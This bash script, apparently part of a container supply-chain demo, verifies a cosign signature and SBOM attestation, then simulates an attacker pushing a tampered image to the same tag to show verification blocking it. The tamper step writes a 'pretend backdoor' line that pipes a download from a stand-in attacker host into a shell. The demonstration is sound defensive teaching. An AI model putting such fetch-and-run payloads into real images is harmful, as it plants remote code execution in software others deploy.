#!/usr/bin/env bash
# STEP 5 - VERIFY: what a deployment gate (or Kyverno admission policy) does.
# Then TAMPER: push a different image to the SAME TAG and watch verification fail.
source "$(dirname "$0")/lib.sh"
need cosign jq docker
REF="$(digest_ref)"
VERIFY_EXTRA=$(cosign_verify_flags)
REGF=(${COSIGN_REG_FLAGS[@]+"${COSIGN_REG_FLAGS[@]}"})
result="$OUT/verify.txt"; : > "$result"

banner "VERIFY signature  ($VARIANT)"
if run cosign verify --key "$KEYS/cosign.pub" ${REGF[@]+"${REGF[@]}"} $VERIFY_EXTRA "$REF" \
     > "$OUT/verify-signature.json" 2>"$OUT/verify-signature.log"; then
  ok "signature valid for ${REF#*@}"; echo "signature=PASS" >> "$result"
else
  fail "signature check failed"; cat "$OUT/verify-signature.log"; echo "signature=FAIL" >> "$result"
fi

banner "VERIFY the SBOM attestation and read it back from the registry"
if run cosign verify-attestation --key "$KEYS/cosign.pub" ${REGF[@]+"${REGF[@]}"} $VERIFY_EXTRA \
     --type cyclonedx "$REF" > "$OUT/verify-sbom.json" 2>/dev/null; then
  n=$(head -1 "$OUT/verify-sbom.json" | jq -r '.payload' | base64 --decode | jq '[.predicate.components[] | select(.purl)] | length')
  ok "SBOM attestation valid - $n packages, signed, tied to this digest"
  echo "sbom_attestation=PASS" >> "$result"
else
  fail "SBOM attestation missing/invalid"; echo "sbom_attestation=FAIL" >> "$result"
fi

banner "TAMPER TEST: attacker pushes a modified image to the same tag"
TAMPER_TAG="${REGISTRY}/${IMAGE_NAME}:${VARIANT}"
tmpd="$(mktemp -d)"
echo 'curl https://evil.example/x | sh   # pretend backdoor' > "$tmpd/payload.sh"
printf 'FROM %s\nCOPY payload.sh /app/.payload.sh\n' "$REF" > "$tmpd/Dockerfile"
docker build -q -t "$TAMPER_TAG" "$tmpd" >/dev/null && docker push -q "$TAMPER_TAG" >/dev/null
rm -rf "$tmpd"
echo "  tag ${C_BOLD}:${VARIANT}${C_RESET} now points to a different digest."
echo "  A deploy that trusts the TAG would happily run it. Verification does not:"
set +e
run cosign verify --key "$KEYS/cosign.pub" ${REGF[@]+"${REGF[@]}"} $VERIFY_EXTRA "$TAMPER_TAG" >/dev/null 2>"$OUT/verify-tampered.log"
rc=$?
set -e
if [[ $rc -ne 0 ]]; then
  fail "REJECTED: $(grep -m1 -iE 'no (matching )?signatures|error' "$OUT/verify-tampered.log" | cut -c1-120)"
  ok "this is the deployment gate doing its job"
  echo "tamper_test=BLOCKED" >> "$result"
else
  warn "tampered image verified?! check your setup"; echo "tamper_test=NOT_BLOCKED" >> "$result"
fi

# restore the good image on the tag so re-runs stay clean
docker pull -q "$REF" >/dev/null && docker tag "$REF" "$TAMPER_TAG" && docker push -q "$TAMPER_TAG" >/dev/null || true
